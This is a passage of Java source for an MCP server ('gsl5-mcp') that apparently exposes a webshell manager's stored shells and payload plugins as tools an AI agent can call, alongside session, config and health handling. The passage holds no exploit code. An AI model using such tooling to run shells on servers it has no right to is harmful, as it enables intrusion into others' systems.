            if (rpcId != null) audit.rpcId = String.valueOf(rpcId);

            if ("initialize".equals(rpcMethod)) {
                if (isNotification) {
                    audit.ok = false;
                    audit.errorCode = "INVALID_REQUEST";
                    McpServerBootstrap.sendJson(ex, audit, 400,
                            McpEnvelope.jsonRpcError(null, -32600, "initialize must be a JSON-RPC request with id", null));
                    return;
                }
                String negotiated = negotiateProtocolVersion(req.get("params"));
                McpSessionManager.McpSession session = sessionManager.createStreamableSession(negotiated);
                audit.sessionId = session.sessionId;
                String respJson = buildInitializeResponse(rpcId, negotiated);
                ex.getResponseHeaders().set("Mcp-Session-Id", session.sessionId);
                ex.getResponseHeaders().set("MCP-Protocol-Version", negotiated);
                writeStreamableResponse(ex, audit, respJson);
                return;
            }

            String sid = ex.getRequestHeaders().getFirst("Mcp-Session-Id");
            if (sid == null || sid.trim().isEmpty()) {
                audit.ok = false;
                audit.errorCode = "MISSING_SESSION_ID";
                McpServerBootstrap.sendErrorJson(ex, audit, 400, "MISSING_SESSION_ID",
                        "Missing Mcp-Session-Id header; initialize a session first via POST /mcp");
                return;
            }
            McpSessionManager.McpSession session = sessionManager.getSession(sid);
            if (session == null) {
                audit.ok = false;
                audit.errorCode = "SESSION_NOT_FOUND";
                McpServerBootstrap.sendErrorJson(ex, audit, 404, "SESSION_NOT_FOUND",
                        "Session not found or expired; re-initialize a new session via POST /mcp");
                return;
            }
            session.touch();
            audit.sessionId = session.sessionId;

            if (isNotification) {
                handleNotification(session.sessionId, rpcMethod, req.get("params"), audit);
                ex.getResponseHeaders().set("Mcp-Session-Id", session.sessionId);
                McpServerBootstrap.sendEmpty(ex, audit, 202);
                return;
            }

            String respJson = dispatchRequest(session.sessionId, rpcMethod, req.get("params"), rpcId, audit);
            ex.getResponseHeaders().set("Mcp-Session-Id", session.sessionId);
            if (session.protocolVersion != null) {
                ex.getResponseHeaders().set("MCP-Protocol-Version", session.protocolVersion);
            }
            writeStreamableResponse(ex, audit, respJson);
            return;
        }

        if ("GET".equalsIgnoreCase(httpMethod)) {
            String accept = ex.getRequestHeaders().getFirst("Accept");
            if (accept == null || !accept.contains("text/event-stream")) {
                audit.ok = false;
                audit.errorCode = "METHOD_NOT_ALLOWED";
                McpServerBootstrap.sendErrorJson(ex, audit, 405, "METHOD_NOT_ALLOWED",
                        "GET /mcp requires Accept: text/event-stream");
                return;
            }
            String sid = ex.getRequestHeaders().getFirst("Mcp-Session-Id");
            if (sid == null || sid.trim().isEmpty()) {
                audit.ok = false;
                audit.errorCode = "MISSING_SESSION_ID";
                McpServerBootstrap.sendErrorJson(ex, audit, 400, "MISSING_SESSION_ID",
                        "GET /mcp requires Mcp-Session-Id header");
                return;
            }
            int rc = sessionManager.attachStreamableSse(sid, ex);
            if (rc == 404) {
                audit.ok = false;
                audit.errorCode = "SESSION_NOT_FOUND";
                McpServerBootstrap.sendErrorJson(ex, audit, 404, "SESSION_NOT_FOUND",
                        "Session not found or expired; re-initialize via POST /mcp");
                return;
            }
            if (rc == 503) {
                audit.ok = false;
                audit.errorCode = "MAX_SSE_SESSIONS";
                McpServerBootstrap.sendErrorJson(ex, audit, 503, "MAX_SSE_SESSIONS",
                        "Maximum concurrent SSE stream limit reached");
                return;
            }
            audit.httpStatus = 200;
            audit.sessionId = sid.trim();
            return;
        }

        if ("DELETE".equalsIgnoreCase(httpMethod)) {
            String sid = ex.getRequestHeaders().getFirst("Mcp-Session-Id");
            if (sid == null || sid.trim().isEmpty()) {
                audit.ok = false;
                audit.errorCode = "MISSING_SESSION_ID";
                McpServerBootstrap.sendErrorJson(ex, audit, 400, "MISSING_SESSION_ID",
                        "DELETE /mcp requires Mcp-Session-Id header");
                return;
            }
            audit.sessionId = sid.trim();
            taskManager.cancelSessionCalls(sid.trim());
            boolean existed = sessionManager.closeSession(sid.trim());
            if (!existed) {
                audit.ok = false;
                audit.errorCode = "SESSION_NOT_FOUND";
                McpServerBootstrap.sendErrorJson(ex, audit, 404, "SESSION_NOT_FOUND",
                        "Session not found or already closed");
                return;
            }
            McpServerBootstrap.sendEmpty(ex, audit, 200);
            return;
        }

        audit.ok = false;
        audit.errorCode = "METHOD_NOT_ALLOWED";
        McpServerBootstrap.sendErrorJson(ex, audit, 405, "METHOD_NOT_ALLOWED", "Method not allowed: " + httpMethod);
    }

    private void writeStreamableResponse(HttpExchange ex, McpObservability.RequestAudit audit, String respJson) throws IOException {
        String accept = ex.getRequestHeaders().getFirst("Accept");
        boolean sseOnly = accept != null
                && accept.contains("text/event-stream")
                && !accept.contains("application/json")
                && !accept.contains("*/*");
        if (sseOnly) {
            byte[] b = ("event: message\ndata: " + respJson + "\n\n").getBytes(StandardCharsets.UTF_8);
            audit.httpStatus = 200;
            audit.responseBytes = b.length;
            ex.getResponseHeaders().set("Content-Type", "text/event-stream; charset=utf-8");
            ex.getResponseHeaders().set("Cache-Control", "no-cache, no-transform");
            ex.sendResponseHeaders(200, b.length);
            ex.getResponseBody().write(b);
            ex.close();
        } else {
            McpServerBootstrap.sendJson(ex, audit, 200, respJson);
        }
    }

    @Override
    public void handleLegacySse(HttpExchange ex, McpObservability.RequestAudit audit) throws IOException {
        if (!"GET".equalsIgnoreCase(ex.getRequestMethod())) {
            audit.ok = false;
            audit.errorCode = "METHOD_NOT_ALLOWED";
            McpServerBootstrap.sendErrorJson(ex, audit, 405, "METHOD_NOT_ALLOWED", "GET required on /sse");
            return;
        }
        McpSessionManager.McpSession session = sessionManager.openLegacySseSession(ex);
        if (session == null) {
            audit.ok = false;
            audit.errorCode = "MAX_SSE_SESSIONS";
            McpServerBootstrap.sendErrorJson(ex, audit, 503, "MAX_SSE_SESSIONS",
                    "Maximum concurrent SSE session limit reached (" + sessionManager.getMaxSseSessions() + ")");
            return;
        }
        audit.httpStatus = 200;
        audit.sessionId = session.sessionId;
    }

    @Override
    public void handleLegacyMessage(HttpExchange ex, McpObservability.RequestAudit audit) throws IOException {
        if (!"POST".equalsIgnoreCase(ex.getRequestMethod())) {
            audit.ok = false;
            audit.errorCode = "METHOD_NOT_ALLOWED";
            McpServerBootstrap.sendErrorJson(ex, audit, 405, "METHOD_NOT_ALLOWED", "POST required on /message");
            return;
        }
        String sid = queryParam(ex, "sessionId");
        if (sid == null || sid.trim().isEmpty()) {
            audit.ok = false;
            audit.errorCode = "MISSING_SESSION_ID";
            McpServerBootstrap.sendErrorJson(ex, audit, 400, "MISSING_SESSION_ID",
                    "Missing sessionId query parameter; connect to /sse to establish a session or upgrade to /mcp");
            return;
        }
        McpSessionManager.McpSession session = sessionManager.getLegacySseSession(sid);
        if (session == null) {
            audit.ok = false;
            audit.errorCode = "SESSION_NOT_FOUND";
            McpServerBootstrap.sendErrorJson(ex, audit, 404, "SESSION_NOT_FOUND",
                    "SSE session not found or disconnected; reconnect to /sse to create a new session");
            return;
        }
        session.touch();
        audit.sessionId = session.sessionId;

        byte[] bodyBytes = securityFilter.readBoundedBody(ex);
        audit.requestBytes = bodyBytes.length;
        String body = new String(bodyBytes, StandardCharsets.UTF_8);

        Map<String, Object> req;
        try {
            req = McpJsonUtil.parseJsonObject(body);
        } catch (Exception e) {
            audit.ok = false;
            audit.errorCode = "PARSE_ERROR";
            McpServerBootstrap.sendJson(ex, audit, 400,
                    McpEnvelope.jsonRpcError(null, -32700, "Parse error: " + e.getMessage(), null));
            return;
        }

        if (!isValidJsonRpcRequest(req)) {
            audit.ok = false;
            audit.errorCode = "INVALID_REQUEST";
            McpServerBootstrap.sendJson(ex, audit, 400,
                    McpEnvelope.jsonRpcError(req.get("id"), -32600, "Invalid Request: require jsonrpc='2.0' and string method", null));
            return;
        }

        String rpcMethod = String.valueOf(req.get("method"));
        Object rpcId = req.get("id");
        boolean isNotification = isJsonRpcNotification(req, rpcMethod);
        audit.rpcMethod = rpcMethod;
        if (rpcId != null) audit.rpcId = String.valueOf(rpcId);

        // Strict Request vs Notification: notifications NEVER produce JSON-RPC responses or SSE events.
        if (isNotification) {
            handleNotification(session.sessionId, rpcMethod, req.get("params"), audit);
            McpServerBootstrap.sendEmpty(ex, audit, 202);
            return;
        }

        String respJson = dispatchRequest(session.sessionId, rpcMethod, req.get("params"), rpcId, audit);
        boolean pushed = sessionManager.pushMessage(session.sessionId, respJson);
        if (!pushed) {
            audit.ok = false;
            audit.errorCode = "SESSION_CLOSED";
            McpServerBootstrap.sendErrorJson(ex, audit, 404, "SESSION_CLOSED",
                    "SSE stream closed before response could be delivered; reconnect to /sse");
            return;
        }
        audit.responseBytes = respJson.getBytes(StandardCharsets.UTF_8).length;
        McpServerBootstrap.sendEmpty(ex, audit, 202);
    }

    @Override
    public void handleHealth(HttpExchange ex, McpObservability.RequestAudit audit) throws IOException {
        if (!"GET".equalsIgnoreCase(ex.getRequestMethod())) {
            audit.ok = false;
            audit.errorCode = "METHOD_NOT_ALLOWED";
            McpServerBootstrap.sendErrorJson(ex, audit, 405, "METHOD_NOT_ALLOWED", "GET required on /health");
            return;
        }
        java.util.Map<String, Object> body = new java.util.LinkedHashMap<String, Object>();
        body.put("status", "ok");
        body.put("running", running);
        body.put("port", port);
        body.put("bind", bindHost);
        body.put("mode", activeConfig.getMode());
        body.put("localFileAccessEnabled", activeConfig.isLocalFileAccessEnabled());
        body.put("auth", "bearer");
        body.put("protocolVersions", SUPPORTED_PROTOCOL_VERSIONS);
        body.put("urls", listAccessUrls());
        body.put("requestId", audit.requestId);
        McpServerBootstrap bs = bootstrap;
        if (bs != null) {
            body.put("metrics", bs.collectMetrics());
        }
        McpServerBootstrap.sendJson(ex, audit, 200, McpJsonUtil.toJson(body));
    }

    @Override
    public void handleConfig(HttpExchange ex, McpObservability.RequestAudit audit) throws IOException {
        if (!activeConfig.isLocalFileAccessEnabled()) {
            audit.ok = false;
            audit.errorCode = "PERMISSION_DENIED";
            McpServerBootstrap.sendErrorJson(ex, audit, 403, "PERMISSION_DENIED",
                    "Local file/config access is disabled (GSL5_MCP_LOCAL_FILE_ENABLED=false)");
            return;
        }
        String httpMethod = ex.getRequestMethod();
        if ("GET".equalsIgnoreCase(httpMethod)) {
            String content = configRead(null);
            java.util.Map<String, Object> body = new java.util.LinkedHashMap<String, Object>();
            body.put("content", content);
            body.put("requestId", audit.requestId);
            McpServerBootstrap.sendJson(ex, audit, 200, McpJsonUtil.toJson(body));
            return;
        }
        if ("POST".equalsIgnoreCase(httpMethod)) {
            if (activeConfig.isReadOnly()) {
                audit.ok = false;
                audit.errorCode = "PERMISSION_DENIED";
                McpServerBootstrap.sendErrorJson(ex, audit, 403, "PERMISSION_DENIED",
                        "Config modification is forbidden in read-only mode");
                return;
            }
            byte[] bodyBytes = securityFilter.readBoundedBody(ex);
            audit.requestBytes = bodyBytes.length;
            String body = new String(bodyBytes, StandardCharsets.UTF_8);
            try {
                McpJsonUtil.loadSafeYamlMap(body);
            } catch (Exception e) {
                audit.ok = false;
                audit.errorCode = "INVALID_YAML";
                McpServerBootstrap.sendErrorJson(ex, audit, 400, "INVALID_YAML",
                        "Invalid YAML content: " + e.getMessage());
                return;
            }
            Files.write(Paths.get("config.yaml"), body.getBytes(StandardCharsets.UTF_8));
            java.util.Map<String, Object> resp = new java.util.LinkedHashMap<String, Object>();
            resp.put("status", "ok");
            resp.put("message", "\u5199\u5165\u6210\u529f");
            resp.put("requestId", audit.requestId);
            McpServerBootstrap.sendJson(ex, audit, 200, McpJsonUtil.toJson(resp));
            return;
        }
        audit.ok = false;
        audit.errorCode = "METHOD_NOT_ALLOWED";
        McpServerBootstrap.sendErrorJson(ex, audit, 405, "METHOD_NOT_ALLOWED", "GET or POST required on /config");
    }

    // ==================== JSON-RPC 2.0 Helpers & Dispatcher ====================

    private static boolean isValidJsonRpcRequest(Map<String, Object> req) {
        if (req == null) return false;
        Object m = req.get("method");
        if (!(m instanceof String) || ((String) m).trim().isEmpty()) return false;
        if (req.containsKey("jsonrpc") && !"2.0".equals(req.get("jsonrpc"))) return false;
        return true;
    }

    private static boolean isJsonRpcNotification(Map<String, Object> req, String method) {
        if (!req.containsKey("id")) return true;
        Object id = req.get("id");
        return id == null && method != null && method.startsWith("notifications/");
    }

    @SuppressWarnings("unchecked")
    private static String negotiateProtocolVersion(Object params) {
        if (params instanceof Map) {
            Object cpv = ((Map<String, Object>) params).get("protocolVersion");
            if (cpv != null) {
                String candidate = String.valueOf(cpv).trim();
                if (SUPPORTED_PROTOCOL_VERSIONS.contains(candidate)) {
                    return candidate;
                }
            }
        }
        return LATEST_PROTOCOL_VERSION;
    }

    private static String buildInitializeResponse(Object id, String protocolVersion) {
        java.util.Map<String, Object> capabilities = new java.util.LinkedHashMap<String, Object>();
        capabilities.put("tools", new java.util.LinkedHashMap<String, Object>());
        java.util.Map<String, Object> serverInfo = new java.util.LinkedHashMap<String, Object>();
        serverInfo.put("name", "gsl5-mcp");
        serverInfo.put("version", "2.1.0");
        java.util.Map<String, Object> result = new java.util.LinkedHashMap<String, Object>();
        result.put("protocolVersion", protocolVersion);
        result.put("capabilities", capabilities);
        result.put("serverInfo", serverInfo);
        return McpEnvelope.jsonRpcResult(id, result);
    }

    @SuppressWarnings("unchecked")
    private void handleNotification(String sessionId, String method, Object params, McpObservability.RequestAudit audit) {
        if ("notifications/initialized".equals(method)) {
            sessionManager.markInitialized(sessionId);
            return;
        }
        if ("notifications/cancelled".equals(method)) {
            Object targetId = null;
            String reason = null;
            if (params instanceof Map) {
                Map<String, Object> pm = (Map<String, Object>) params;
                targetId = pm.get("requestId");
                if (pm.get("reason") != null) reason = String.valueOf(pm.get("reason"));
            }
            boolean hit = taskManager.cancelInFlight(sessionId, targetId, reason);
            if (audit != null) audit.cancelled = hit;
        }
    }

    @SuppressWarnings("unchecked")
    private String dispatchRequest(String sessionId, String method, Object params, Object id,
                                   McpObservability.RequestAudit audit) {
        try {
            switch (method) {
                case "initialize": {
                    String pv = negotiateProtocolVersion(params);
                    McpSessionManager.McpSession s = sessionManager.getSession(sessionId);
                    if (s != null) s.protocolVersion = pv;
                    return buildInitializeResponse(id, pv);
                }
                case "ping": {
                    return McpEnvelope.jsonRpcResult(id, new java.util.LinkedHashMap<String, Object>());
                }
                case "tools/list": {
                    return toolsList(id);
                }
                case "tools/call": {
                    return toolsCall(sessionId, params, id, audit);
                }
                default: {
                    if (audit != null) {
                        audit.ok = false;
                        audit.errorCode = "METHOD_NOT_FOUND";
                    }
                    return McpEnvelope.jsonRpcError(id, -32601, "Method not found: " + method, null);
                }
            }
        } catch (Exception e) {
            if (audit != null) {
                audit.ok = false;
                audit.errorCode = "INTERNAL_ERROR";
            }
            return McpEnvelope.jsonRpcError(id, -32603,
                    e.getMessage() != null ? e.getMessage() : e.getClass().getSimpleName(), null);
        }
    }

    // ==================== PLUGIN TOOLS (scanned @McpTool) ====================
    private static final java.util.List<PluginToolInfo> PLUGIN_TOOLS = new java.util.ArrayList<>();
    private static volatile boolean pluginToolsScanned = false;

    private static class PluginToolInfo {
        final String name;
        final Class<?> pluginClass;
        final String payloadName;
        final java.lang.reflect.Method method;
        final McpTool ann;
        PluginToolInfo(String name, Class<?> pluginClass, String payloadName,
                       java.lang.reflect.Method method, McpTool ann) {
            this.name = name; this.pluginClass = pluginClass; this.payloadName = payloadName;
            this.method = method; this.ann = ann;
        }
    }

    private static synchronized void scanPluginTools() {
        if (pluginToolsScanned) return;
        pluginToolsScanned = true;
        try {
            java.util.List<Class> classes = scanPluginClasses();
            for (Class<?> clazz : classes) {
                registerPluginClassTools(clazz, null);
            }
            try {
                String[] extJars = core.Db.getAllPlugin();
                if (extJars != null) {
                    for (String p : extJars) {
                        if (p != null && !p.trim().isEmpty()) {
                            java.io.File jf = new java.io.File(p.trim());
                            if (jf.isFile()) {
                                scanExternalPluginJarInternal(jf, null, null);
                            }
                        }
                    }
                }
            } catch (Throwable ignore) { }
        } catch (Throwable e) {
            System.out.println("[MCP] scanPluginTools error: " + e);
        }
    }

    private static void registerPluginClassTools(Class<?> clazz, java.util.List<String> discoveredTools) {
        if (clazz == null) return;
        try {
            PluginAnnotation pa = clazz.getAnnotation(PluginAnnotation.class);
            if (pa == null) return;
            for (java.lang.reflect.Method m : clazz.getMethods()) {
                McpTool ann = m.getAnnotation(McpTool.class);
                if (ann == null) continue;
                String toolName = ann.name().isEmpty() ? m.getName() : ann.name();
                String fullName = "plugin_" + clazz.getSimpleName() + "_" + toolName;
                boolean exists = false;
                for (PluginToolInfo cur : PLUGIN_TOOLS) {
                    if (cur.name.equals(fullName) && cur.pluginClass.equals(clazz)) {
                        exists = true;
                        break;
                    }
                }
                if (!exists) {
                    PLUGIN_TOOLS.add(new PluginToolInfo(fullName, clazz, pa.payloadName(), m, ann));
                    System.out.println("[MCP] plugin tool: " + fullName + " -> " + clazz.getName());
                }
                if (discoveredTools != null && !discoveredTools.contains(fullName)) {
                    discoveredTools.add(fullName);
                }
            }
        } catch (Throwable ignore) { }
    }

    private static final java.util.Map<String, java.util.Set<String>> EXTERNAL_JAR_CLASSES =
            new java.util.concurrent.ConcurrentHashMap<String, java.util.Set<String>>();

    public static synchronized java.util.Map<String, Object> inspectPluginJar(java.io.File jarFile) {
        return scanExternalPluginJar(jarFile, false);
    }

    public static synchronized java.util.Map<String, Object> scanExternalPluginJar(java.io.File jarFile) {
        return scanExternalPluginJar(jarFile, true);
    }

    public static synchronized int unregisterExternalPluginJar(String jarPath) {
        if (jarPath == null || jarPath.trim().isEmpty()) return 0;
        String raw = jarPath.trim();
        String canonical = raw;
        try { canonical = new java.io.File(raw).getCanonicalPath(); } catch (Exception ignored) {}
        java.util.Set<String> classNames = EXTERNAL_JAR_CLASSES.remove(canonical);
        if (classNames == null) classNames = EXTERNAL_JAR_CLASSES.remove(raw);
        if (classNames == null || classNames.isEmpty()) {
            java.io.File jf = new java.io.File(raw);
            if (jf.isFile()) {
                classNames = new java.util.LinkedHashSet<String>();
                try (java.util.jar.JarFile jar = new java.util.jar.JarFile(jf)) {
                    java.util.Enumeration<java.util.jar.JarEntry> en = jar.entries();
                    while (en.hasMoreElements()) {
                        java.util.jar.JarEntry je = en.nextElement();
                        String n = je.getName();
                        if (n != null && n.endsWith(".class") && !n.contains("$")) {
                            classNames.add(n.substring(0, n.length() - 6).replace('/', '.'));
                        }
                    }
                } catch (Throwable ignored) {}
            }
        }
        int removed = 0;
        if (classNames != null && !classNames.isEmpty()) {
            java.util.Iterator<PluginToolInfo> it = PLUGIN_TOOLS.iterator();
            while (it.hasNext()) {
                PluginToolInfo info = it.next();
                if (info.pluginClass != null && classNames.contains(info.pluginClass.getName())) {
                    it.remove();
                    removed++;
                }
            }
        }
        cachedAllToolsTemplate = null;
        if (toolDispatcher != null) {
            try { toolDispatcher.invalidateSchemaCache(); } catch (Throwable ignored) {}
        }
        return removed;
    }

    private static java.util.Map<String, Object> scanExternalPluginJar(java.io.File jarFile, boolean registerTools) {
        java.util.List<String> pluginClasses = new java.util.ArrayList<String>();
        java.util.List<String> mcpTools = new java.util.ArrayList<String>();
        java.util.Map<String, Object> res = new java.util.LinkedHashMap<String, Object>();
        res.put("exists", jarFile != null && jarFile.isFile());
        res.put("size", jarFile != null && jarFile.isFile() ? jarFile.length() : 0L);
        if (jarFile != null && jarFile.isFile()) {
            if (registerTools) {
                scanPluginTools();
            }
            core.ApplicationContext.loadExternalPluginJar(jarFile);
            scanExternalPluginJarInternal(jarFile, pluginClasses, registerTools ? mcpTools : null);
            try {
                String canonical = jarFile.getCanonicalPath();
                if (!pluginClasses.isEmpty()) {
                    EXTERNAL_JAR_CLASSES.put(canonical, new java.util.LinkedHashSet<String>(pluginClasses));
                }
            } catch (Throwable ignored) {}
            if (!registerTools) {
                for (String clsName : pluginClasses) {
                    try {
                        Class<?> clazz = Class.forName(clsName, false, core.ApplicationContext.getPluginClassLoader());
                        for (java.lang.reflect.Method m : clazz.getMethods()) {
                            McpTool ann = m.getAnnotation(McpTool.class);
                            if (ann == null) continue;
                            String tn = ann.name().isEmpty() ? m.getName() : ann.name();
                            String full = "plugin_" + clazz.getSimpleName() + "_" + tn;
                            if (!mcpTools.contains(full)) mcpTools.add(full);
                        }
                    } catch (Throwable ignore) { }
                }
            } else {
                cachedAllToolsTemplate = null;
                if (toolDispatcher != null) {
                    toolDispatcher.invalidateSchemaCache();
                }
            }
        }
        res.put("pluginClasses", pluginClasses);
        res.put("mcpTools", mcpTools);
        return res;
    }

    private static void scanExternalPluginJarInternal(java.io.File jarFile,
                                                      java.util.List<String> pluginClasses,
                                                      java.util.List<String> registeredTools) {
        if (jarFile == null || !jarFile.isFile()) return;
        ClassLoader loader = core.ApplicationContext.getPluginClassLoader();
        try (java.util.jar.JarFile jf = new java.util.jar.JarFile(jarFile)) {
            java.util.Enumeration<java.util.jar.JarEntry> en = jf.entries();
            while (en.hasMoreElements()) {
                String n = en.nextElement().getName();
                if (!n.endsWith(".class") || n.indexOf('$') >= 0) continue;
                String cn = n.substring(0, n.length() - 6).replace('/', '.');
                try {
                    Class<?> c = Class.forName(cn, false, loader);
                    if (c.getAnnotation(PluginAnnotation.class) != null) {
                        if (pluginClasses != null && !pluginClasses.contains(cn)) {
                            pluginClasses.add(cn);
                        }
                        if (registeredTools != null || pluginClasses == null) {
                            registerPluginClassTools(c, registeredTools);
                        }
                    }
                } catch (Throwable ignore) { }
            }
        } catch (Throwable ignore) { }
    }

    /** Scan plugin classes without touching ApplicationContext (its static init can fail headless). */
    private static java.util.List<Class> scanPluginClasses() {
        java.util.List<Class> out = new java.util.ArrayList<>();
        java.util.Set<String> seenNames = new java.util.HashSet<>();
        try {
            // Probe a guaranteed .class resource because Fat JARs often omit explicit directory entries like /shells/plugins/
            java.net.URL markerUrl = McpService.class.getResource("/shells/plugins/generic/McpService.class");
            if (markerUrl != null) {
                if ("jar".equals(markerUrl.getProtocol())) {
                    java.net.JarURLConnection conn = (java.net.JarURLConnection) markerUrl.openConnection();
                    scanPluginJar(conn.getJarFile(), out, seenNames);
                } else if ("file".equals(markerUrl.getProtocol())) {
                    java.io.File markerFile = new java.io.File(markerUrl.toURI());
                    java.io.File genericDir = markerFile.getParentFile();
                    java.io.File pluginsDir = genericDir != null ? genericDir.getParentFile() : null;
                    if (pluginsDir != null && pluginsDir.isDirectory()) {
                        collectPluginClasses(pluginsDir, out, seenNames);
                    }
                }
            }
            if (out.isEmpty()) {
                java.net.URL dirUrl = McpService.class.getResource("/shells/plugins/");
                if (dirUrl != null) {
                    if ("jar".equals(dirUrl.getProtocol())) {
                        java.net.JarURLConnection conn = (java.net.JarURLConnection) dirUrl.openConnection();
                        scanPluginJar(conn.getJarFile(), out, seenNames);
                    } else if ("file".equals(dirUrl.getProtocol())) {
                        collectPluginClasses(new java.io.File(dirUrl.toURI()), out, seenNames);
                    }
                }
            }
            if (out.isEmpty()) {
                java.security.CodeSource cs = McpService.class.getProtectionDomain().getCodeSource();
                if (cs != null && cs.getLocation() != null) {
                    java.io.File loc = new java.io.File(cs.getLocation().toURI());
                    if (loc.isFile() && loc.getName().endsWith(".jar")) {
                        try (java.util.jar.JarFile jf = new java.util.jar.JarFile(loc)) {
                            scanPluginJar(jf, out, seenNames);
                        }
                    } else if (loc.isDirectory()) {
                        java.io.File pDir = new java.io.File(loc, "shells/plugins");
                        if (pDir.isDirectory()) {
                            collectPluginClasses(pDir, out, seenNames);
                        }
                    }
                }
            }
        } catch (Exception e) {
            System.out.println("[MCP] scanPluginClasses error: " + e);
        }
        return out;
    }

    private static void scanPluginJar(java.util.jar.JarFile jar, java.util.List<Class> out, java.util.Set<String> seenNames) {
        if (jar == null) return;
        java.util.Enumeration<java.util.jar.JarEntry> en = jar.entries();
        while (en.hasMoreElements()) {
            String n = en.nextElement().getName();
            if (n.startsWith("shells/plugins/") && n.endsWith(".class") && n.indexOf('$') < 0) {
                String cn = n.substring(0, n.length() - 6).replace('/', '.');
                addPluginClassIfAnnotated(cn, out, seenNames);
            }
        }
    }

    private static void collectPluginClasses(java.io.File dir, java.util.List<Class> out, java.util.Set<String> seenNames) {
        java.io.File[] fs = dir.listFiles();
        if (fs == null) return;
        for (java.io.File f : fs) {
            if (f.isDirectory()) {
                collectPluginClasses(f, out, seenNames);
            } else if (f.getName().endsWith(".class") && f.getName().indexOf('$') < 0) {
                String rel = f.getPath().replace('\\', '/');
                int idx = rel.indexOf("shells/plugins/");
                if (idx < 0) continue;
                String cn = rel.substring(idx).replace('/', '.').replace(".class", "");
                addPluginClassIfAnnotated(cn, out, seenNames);
            }
        }
    }

    private static void addPluginClassIfAnnotated(String className, java.util.List<Class> out, java.util.Set<String> seenNames) {
        if (!seenNames.add(className)) return;
        try {
            Class<?> c = Class.forName(className, false, McpService.class.getClassLoader());
            if (c.getAnnotation(PluginAnnotation.class) != null) {
                out.add(c);
            }
        } catch (Throwable ignore) { }
    }

    private static PluginToolInfo findPluginTool(String name) {
        scanPluginTools();
        for (PluginToolInfo info : PLUGIN_TOOLS) {
            if (info.name.equals(name)) return info;
        }
        return null;
    }

    private static String pluginToolSchema(PluginToolInfo info) {
        StringBuilder props = new StringBuilder("{");
        StringBuilder required = new StringBuilder();
        boolean first = true;
        for (McpParam pr : info.ann.params()) {
            if (!first) props.append(",");
            first = false;
            String t = pr.type() == null ? "string" : pr.type().toLowerCase();
            String jt = t.equals("int") || t.equals("integer") ? "integer"
                    : (t.equals("bool") || t.equals("boolean")) ? "boolean" : "string";
            props.append("\"").append(esc(pr.name())).append("\":{\"type\":\"").append(jt)
                  .append("\",\"description\":\"").append(esc(pr.desc())).append("\"");
            if (pr.defaultValue() != null && !pr.defaultValue().isEmpty()) {
                props.append(",\"default\":\"").append(esc(pr.defaultValue())).append("\"");
            }
            props.append("}");
            if (pr.required()) {
                if (required.length() > 0) required.append(",");
                required.append("\"").append(esc(pr.name())).append("\"");
            }
        }
        props.append("}");
        if (required.length() > 0) props.append(",\"required\":[").append(required).append("]");
        return "{\"type\":\"object\",\"properties\":" + props + "}";
    }

    private String callPluginTool(String name, Map<String, Object> a) {
        try {
            scanPluginTools();
            PluginToolInfo first = null;
            for (PluginToolInfo info : PLUGIN_TOOLS) {
                if (info.name.equals(name)) { first = info; break; }
            }
            if (first == null) {
                throw McpToolException.invalidParam("Unknown tool: " + name);
            }
            for (McpParam pr : first.ann.params()) {
                if (pr.required() && isBlank(a.get(pr.name()))) {
                    throw McpToolException.invalidParam("Missing required parameter: " + pr.name());
                }
            }
            ShellEntity sh = getShellInit(a);
            PluginToolInfo info = null;
            for (PluginToolInfo t : PLUGIN_TOOLS) {
                if (t.name.equals(name) && payloadMatches(sh, t.payloadName)) { info = t; break; }
            }
            if (info == null) {
                Payload plDbg = sh.getPayloadModule();
                String plName = plDbg == null ? "null" : plDbg.getClass().getName();
                throw McpToolException.unsupported("Tool '" + name + "' does not support shell payload type: " + plName);
            }
            Plugin p = (Plugin) info.pluginClass.newInstance();
            Object result;
            try {
                p.init(sh);
                result = info.method.invoke(p, new Object[]{ a });
            } finally {
                try { p.close(); } catch (Throwable ignore) { }
            }
            return serializeResult(result, sh);
        } catch (McpToolException mte) {
            throw mte;
        } catch (java.lang.reflect.InvocationTargetException ite) {
            Throwable c = ite.getCause();
            throw McpToolException.classify(c != null ? c : ite);
        } catch (Exception e) {
            throw McpToolException.classify(e);
        }
    }

    /** Short stack trace for MCP responses: message + top frames. */
    private static String briefTrace(Throwable t) {
        java.io.StringWriter sw = new java.io.StringWriter();
        t.printStackTrace(new java.io.PrintWriter(sw));
        String trace = sw.toString();
        String[] lines = trace.split("\n");
        StringBuilder sb = new StringBuilder();
        int max = Math.min(lines.length, 15);
        for (int i = 0; i < max; i++) sb.append(lines[i]).append("\n");
        if (lines.length > max) sb.append("... (truncated)");
        return sb.toString();
    }

    private static boolean payloadMatches(ShellEntity sh, String payloadName) {
        if (payloadName == null || payloadName.isEmpty()) return true;
        Payload pl = sh.getPayloadModule();
        if (pl == null) return false;
        Class<?> c = pl.getClass();
        while (c != null && c != Object.class) {
            PayloadAnnotation an = c.getAnnotation(PayloadAnnotation.class);
            if (an != null) return payloadName.equals(an.Name());
            c = c.getSuperclass();
        }
        return false;
    }

    private static String serializeResult(Object r, ShellEntity sh) {
        if (r == null) return "";
        if (r instanceof byte[]) {
            byte[] b = (byte[]) r;
            String enc = sh != null && sh.getEncoding() != null ? sh.getEncoding() : "UTF-8";
            try { return new String(b, enc); } catch (Exception e) { return new String(b); }
        }
        return String.valueOf(r);
    }

    // ==================== TOOLS LIST ====================
    private String toolsList(Object id) {
        ensureDisabledToolsLoaded();
        java.util.List<java.util.Map<String, Object>> enabled = new java.util.ArrayList<java.util.Map<String, Object>>();
        for (java.util.Map<String, Object> tool : getAllToolsTemplate()) {
            Object nObj = tool.get("name");
            if (nObj != null && isToolEnabled(String.valueOf(nObj))) {
                enabled.add(tool);
            }
        }
        java.util.Map<String, Object> res = new java.util.LinkedHashMap<String, Object>();
        res.put("tools", enabled);
        return McpEnvelope.jsonRpcResult(id, res);
    }

    private String buildRawToolsListJson(Object id) {
        StringBuilder sb = new StringBuilder();
        sb.append("{\"jsonrpc\":\"2.0\",\"id\":").append(toJson(id)).append(",\"result\":{\"tools\":[");
        // Shell CRUD (5)
        sb.append(t("shell_list","\u5217\u51fa\u6240\u6709 Shell \u914d\u7f6e", p("group",s("\u5206\u7ec4\uff0c\u9ed8\u8ba4 /"))));
        sb.append(",").append(t("shell_get","\u83b7\u53d6\u5355\u4e2a Shell \u5b8c\u6574\u914d\u7f6e", p("shellId",s("\u5fc5\u586b"))));
